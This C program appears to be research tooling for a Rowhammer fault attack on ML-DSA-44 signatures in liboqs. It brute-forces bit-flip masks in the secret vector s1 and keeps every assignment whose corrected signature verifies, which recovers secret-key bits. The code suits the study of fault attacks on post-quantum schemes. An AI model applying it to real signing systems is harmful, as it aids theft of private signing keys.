// 32 位日志窗口内的无真值故障掩码扩展校正。
// 保存所有验签有效的比特分配，不在 C 中取“首个命中”作为秘密结论。
#define MLD_CONFIG_FILE "config_c.h"
#include <oqs/oqs.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <time.h>
#include <omp.h>
#include "oqs_ref/polyvec.h"
#include "oqs_ref/packing.h"
#include "oqs_ref/poly_kl.h"

#define S1_LEN 384
#define MAX_AFF 16
#define MAX_OPTS 5
#define MAX_ROWS 4096
#define MAX_MISSES 4096
#define COMBO_CAP 200000ULL
#define CANDIDATE_CAP 2048

static const char MSG[] = "Rowhammer-PQC fault injection demo message";

typedef struct {
  int line, off, shift;
  uint32_t mask;
  char tag[128], sigpath[512];
} Rec;

typedef struct { int coeff, nopt, dv[MAX_OPTS]; uint8_t flip3, bits[MAX_OPTS]; } Aff;

typedef struct {
  uint32_t full_mask;
  int n_coeff, coeff[MAX_AFF], dv[MAX_AFF], equiv;
  uint8_t bits[MAX_AFF], flip3[MAX_AFF];
} Candidate;

typedef struct {
  int line, status, overflow;
  Candidate *candidates;
  int n_candidates, cap_candidates;
  unsigned long long tries, verify_calls, mask_candidates;
  double seconds;
  char tag[128];
} Result;

typedef struct {
  const OQS_SIG *oqs;
  const uint8_t *pk, *sig0;
  const mld_polyvecl *z0;
  const mld_poly *challenge;
  Aff aff[MAX_AFF];
  int n_aff, optsel[MAX_AFF];
  uint32_t current_mask;
  Result *res;
} SearchCtx;

static double now_sec(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return ts.tv_sec + ts.tv_nsec * 1e-9;
}

static int read_file(const char *path, uint8_t *buf, size_t expected) {
  FILE *f = fopen(path, "rb");
  if (!f) return 0;
  size_t n = fread(buf, 1, expected + 1, f);
  fclose(f);
  return n == expected;
}

static int build_aff(Aff *aff, uint32_t mask, int off, int shift) {
  int n = 0;
  int s1_abs = (off + shift) % S1_LEN;
  for (int b = 0; b < 32; b++) {
    if (!((mask >> b) & 1U)) continue;
    int lane = b / 8, bit = b % 8;
    int abs_byte = (s1_abs + lane) % S1_LEN;
    int bitpos = abs_byte * 8 + bit;
    int ci = bitpos / 3, bic = bitpos % 3;
    int k;
    for (k = 0; k < n; k++) if (aff[k].coeff == ci) break;
    if (k == n) {
      if (n >= MAX_AFF) return -1;
      aff[k].coeff = ci;
      aff[k].flip3 = 0;
      aff[k].nopt = 0;
      n++;
    }
    aff[k].flip3 |= (uint8_t)(1U << bic);
  }
  for (int k = 0; k < n; k++) {
    int seen[MAX_OPTS], ns = 0;
    aff[k].nopt = 0;
    for (int st = 4; st >= 0; st--) {
      int st2 = st ^ aff[k].flip3;
      int dv = st - st2;
      if (!dv) continue;
      int dup = 0;
      for (int j = 0; j < ns; j++) if (seen[j] == dv) dup = 1;
      if (dup) continue;
      seen[ns++] = dv;
      int o = aff[k].nopt++;
      aff[k].dv[o] = dv;
      aff[k].bits[o] = (uint8_t)(st & aff[k].flip3);
    }
  }
  return n;
}

static int norm_ok(const mld_polyvecl *z) {
  const int bound = MLDSA_GAMMA1 - MLDSA_BETA;
  for (int p = 0; p < MLDSA_L; p++)
    for (int i = 0; i < MLDSA_N; i++) {
      int32_t v = z->vec[p].coeffs[i];
      if (v >= bound || v <= -bound) return 0;
    }
  return 1;
}

static int same_assignment(const Candidate *c, const SearchCtx *ctx) {
  if (c->n_coeff != ctx->n_aff) return 0;
  for (int k = 0; k < ctx->n_aff; k++) {
    int o = ctx->optsel[k];
    if (c->coeff[k] != ctx->aff[k].coeff ||
        c->dv[k] != ctx->aff[k].dv[o] ||
        c->bits[k] != ctx->aff[k].bits[o] ||
        c->flip3[k] != ctx->aff[k].flip3) return 0;
  }
  return 1;
}

static void add_candidate(SearchCtx *ctx) {
  Result *r = ctx->res;
  for (int i = 0; i < r->n_candidates; i++) {
    if (same_assignment(&r->candidates[i], ctx)) {
      r->candidates[i].equiv++;
      return;
    }
  }
  if (r->n_candidates >= CANDIDATE_CAP) { r->overflow = 1; return; }
  if (r->n_candidates == r->cap_candidates) {
    int nc = r->cap_candidates ? r->cap_candidates * 2 : 8;
    Candidate *p = realloc(r->candidates, (size_t)nc * sizeof(Candidate));
    if (!p) { r->overflow = 1; return; }
    r->candidates = p;
    r->cap_candidates = nc;
  }
  Candidate *c = &r->candidates[r->n_candidates++];
  memset(c, 0, sizeof(*c));
  c->full_mask = ctx->current_mask;
  c->n_coeff = ctx->n_aff;
  c->equiv = 1;
  for (int k = 0; k < ctx->n_aff; k++) {
    int o = ctx->optsel[k];
    c->coeff[k] = ctx->aff[k].coeff;
    c->dv[k] = ctx->aff[k].dv[o];
    c->bits[k] = ctx->aff[k].bits[o];
    c->flip3[k] = ctx->aff[k].flip3;
  }
}

static void search_combo(SearchCtx *ctx, int depth) {
  if (depth < ctx->n_aff) {
    for (int o = 0; o < ctx->aff[depth].nopt; o++) {
      ctx->optsel[depth] = o;
      search_combo(ctx, depth + 1);
    }
    return;
  }

  ctx->res->tries++;
  mld_polyvecl z = *ctx->z0;
  for (int k = 0; k < ctx->n_aff; k++) {
    int ci = ctx->aff[k].coeff, p = ci / MLDSA_N, j = ci % MLDSA_N;
    int dv = ctx->aff[k].dv[ctx->optsel[k]];
    for (int i = 0; i < MLDSA_N; i++) {
      int32_t cv = (i >= j) ? ctx->challenge->coeffs[i - j]
                            : -ctx->challenge->coeffs[i - j + MLDSA_N];
      z.vec[p].coeffs[i] -= dv * cv;
    }
  }
  if (!norm_ok(&z)) return;

  uint8_t sig2[MLDSA_CRYPTO_BYTES];
  memcpy(sig2, ctx->sig0, MLDSA_CRYPTO_BYTES);
  for (int p = 0; p < MLDSA_L; p++) mld_pack_sig_z(sig2, &z.vec[p], p);
  ctx->res->verify_calls++;
  if (ctx->oqs->verify(MSG, sizeof(MSG) - 1, sig2, sizeof(sig2), ctx->pk) == OQS_SUCCESS)
    add_candidate(ctx);
}

static void try_mask(SearchCtx *ctx, uint32_t full_mask, int off, int shift) {
  Aff aff[MAX_AFF];
  int n = build_aff(aff, full_mask, off, shift);
  if (n <= 0) return;
  unsigned long long combos = 1;
  for (int k = 0; k < n; k++) {
    if (!aff[k].nopt) return;
    combos *= (unsigned)aff[k].nopt;
    if (combos > COMBO_CAP) return;
  }
  ctx->res->mask_candidates++;
  memcpy(ctx->aff, aff, sizeof(Aff) * n);
  ctx->n_aff = n;
  ctx->current_mask = full_mask;
  search_combo(ctx, 0);
}

static void process_one(const Rec *rec, const uint8_t *pk, int max_extra, Result *res) {
  double t0 = now_sec();
  memset(res, 0, sizeof(*res));
  res->line = rec->line;
  snprintf(res->tag, sizeof(res->tag), "%s", rec->tag);
  uint8_t sig0[MLDSA_CRYPTO_BYTES];
  if (!read_file(rec->sigpath, sig0, sizeof(sig0))) {
    res->status = -1;
    res->seconds = now_sec() - t0;
    return;
  }
  const OQS_SIG *oqs = OQS_SIG_new(OQS_SIG_alg_ml_dsa_44);
  if (!oqs) { res->status = -2; res->seconds = now_sec() - t0; return; }
  mld_polyvecl z0;
  mld_poly challenge;
  mld_polyvecl_unpack_z(&z0, sig0 + MLDSA_SIG_Z_OFFSET);
  mld_poly_challenge(&challenge, sig0);
  SearchCtx ctx;
  memset(&ctx, 0, sizeof(ctx));
  ctx.oqs = oqs; ctx.pk = pk; ctx.sig0 = sig0; ctx.z0 = &z0;
  ctx.challenge = &challenge; ctx.res = res;

  int zero[4], nz = 0;
  for (int lane = 0; lane < 4; lane++)
    if (!((rec->mask >> (8 * lane)) & 255U)) zero[nz++] = lane;
  for (int a = 0; a < nz; a++)
    for (int v = 1; v < 256; v++)
      try_mask(&ctx, rec->mask | ((uint32_t)v << (8 * zero[a])), rec->off, rec->shift);

  if (max_extra >= 2) {
    for (int a = 0; a < nz; a++)
      for (int b = a + 1; b < nz; b++)
        for (int v1 = 1; v1 < 256; v1++)
          for (int v2 = 1; v2 < 256; v2++) {
            uint32_t fm = rec->mask | ((uint32_t)v1 << (8 * zero[a]))
                                    | ((uint32_t)v2 << (8 * zero[b]));
            try_mask(&ctx, fm, rec->off, rec->shift);
          }
  }
  OQS_SIG_free((OQS_SIG *)oqs);
  res->status = res->n_candidates > 0 ? 1 : 0;
  res->seconds = now_sec() - t0;
}

static int parse_csv(const char *path, Rec *recs, int max_rows) {
  FILE *f = fopen(path, "r");
  if (!f) return 0;
  char line[2048];
  int n = 0;
  while (fgets(line, sizeof(line), f) && n < max_rows) {
    if (strncmp(line, "S1FLIP,", 7)) continue;
    char *fields[12] = {0}, *p = line;
    int nf = 0;
    fields[nf++] = p;
    for (; *p && nf < 12; p++) if (*p == ',') { *p = 0; fields[nf++] = p + 1; }
    if (nf < 8) continue;
    Rec *r = &recs[n++];
    memset(r, 0, sizeof(*r));
    r->line = n;
    r->off = atoi(fields[4]);
    r->mask = (uint32_t)strtoul(fields[5], NULL, 0);
    r->shift = nf > 8 ? atoi(fields[8]) : 0;
    snprintf(r->tag, sizeof(r->tag), "r%s_s%s_%s", fields[2], fields[3], fields[1]);
  }
  fclose(f);
  return n;
}

static void write_candidate(FILE *out, const Candidate *c) {
  fprintf(out, "{\"mask\":\"0x%08x\",\"equiv\":%d,\"coeffs\":[", c->full_mask, c->equiv);
  for (int k = 0; k < c->n_coeff; k++) {
    fprintf(out, "%s{\"coeff\":%d,\"dv\":%d,\"bits\":{", k ? "," : "", c->coeff[k], c->dv[k]);
    int first = 1;
    for (int b = 0; b < 3; b++) {
      if (!((c->flip3[k] >> b) & 1)) continue;
      fprintf(out, "%s\"%d\":%d", first ? "" : ",", b, (c->bits[k] >> b) & 1);
      first = 0;
    }
    fprintf(out, "}}");
  }
  fprintf(out, "]}");
}

int main(int argc, char **argv) {
  if (argc < 7) {
    fprintf(stderr, "用法: %s misses.txt flips.csv faulty_dir pk out.jsonl max_extra_lanes [threads] [limit]\n", argv[0]);
    return 2;
  }
  int max_extra = atoi(argv[6]);
  int threads = argc > 7 ? atoi(argv[7]) : 8;
  int limit = argc > 8 ? atoi(argv[8]) : 0;
  static Rec recs[MAX_ROWS];
  int nrows = parse_csv(argv[2], recs, MAX_ROWS);
  if (!nrows) { fprintf(stderr, "CSV 读取失败\n"); return 2; }
  for (int i = 0; i < nrows; i++)
    snprintf(recs[i].sigpath, sizeof(recs[i].sigpath), "%s/s1sig_%s_0.bin", argv[3], recs[i].tag);

  int misses[MAX_MISSES], nm = 0;
  FILE *mf = fopen(argv[1], "r");
  if (!mf) return 2;
  while (nm < MAX_MISSES && fscanf(mf, "%d", &misses[nm]) == 1) nm++;
  fclose(mf);
  if (limit && limit < nm) nm = limit;
  uint8_t pk[MLDSA_CRYPTO_PUBLICKEYBYTES];
  if (!read_file(argv[4], pk, sizeof(pk))) { fprintf(stderr, "PK 读取失败\n"); return 2; }
  static Result results[MAX_MISSES];

  #pragma omp parallel for num_threads(threads) schedule(dynamic)
  for (int i = 0; i < nm; i++) {
    int ln = misses[i];
    if (ln < 1 || ln > nrows) { results[i].status = -3; continue; }
    process_one(&recs[ln - 1], pk, max_extra, &results[i]);
    #pragma omp critical
    fprintf(stderr, "[%d/%d] line=%d %s status=%d candidates=%d overflow=%d masks=%llu tries=%llu verify=%llu %.2fs\n",
            i + 1, nm, ln, recs[ln - 1].tag, results[i].status,
            results[i].n_candidates, results[i].overflow,
            results[i].mask_candidates, results[i].tries, results[i].verify_calls, results[i].seconds);
  }

  FILE *out = fopen(argv[5], "w");
  if (!out) return 2;
  for (int i = 0; i < nm; i++) {
    Result *r = &results[i];
    fprintf(out, "{\"line\":%d,\"tag\":\"%s\",\"status\":%s,"
                 "\"mask_candidates\":%llu,\"tries\":%llu,\"verify_calls\":%llu,\"seconds\":%.6f,"
                 "\"candidate_count\":%d,\"overflow\":%s,\"candidates\":[",
            r->line, r->tag,
            r->status == 1 ? "\"hit\"" : r->status == 0 ? "\"miss\"" : "\"error\"",
            r->mask_candidates, r->tries, r->verify_calls, r->seconds,
            r->n_candidates, r->overflow ? "true" : "false");
    for (int k = 0; k < r->n_candidates; k++) {
      if (k) fputc(',', out);
      write_candidate(out, &r->candidates[k]);
    }
    fprintf(out, "]}\n");
    free(r->candidates);
  }
  fclose(out);
  return 0;
}
